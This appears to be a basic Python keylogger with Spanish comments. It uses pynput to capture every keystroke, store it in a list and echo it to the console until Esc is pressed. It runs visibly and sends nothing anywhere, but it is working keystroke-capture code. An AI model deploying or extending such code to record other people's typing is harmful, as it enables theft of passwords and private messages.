from pynput import keyboard

#array cadena de caracteres 
keys = []


def convertir_string(key): 
    try:
        return key.char
    except AttributeError:
        return f"<{key.name}>"


def presionar_tecla(key):
    s = convertir_string(key)
    keys.append(s)
    print(f"presionar_tecla: {s}")
    
    try:
        print(f"Tecla presionada: {key.char}")
    except AttributeError:
        print(f"Tecla especial presionada: {key}")


def soltar_tecla(key):
    s = convertir_string(key)
    print(f"Soltada: {s}")

    if key == keyboard.Key.esc:
        print("Saliendo...")
        # Detener el listener
        return False
    

def main():
    print("Iniciando keylogger...")
    print("Presiona 'Esc' para salir.")
    with keyboard.Listener(on_press=presionar_tecla, on_release=soltar_tecla) as listener:
        listener.join()

if __name__ == "__main__":
    main()
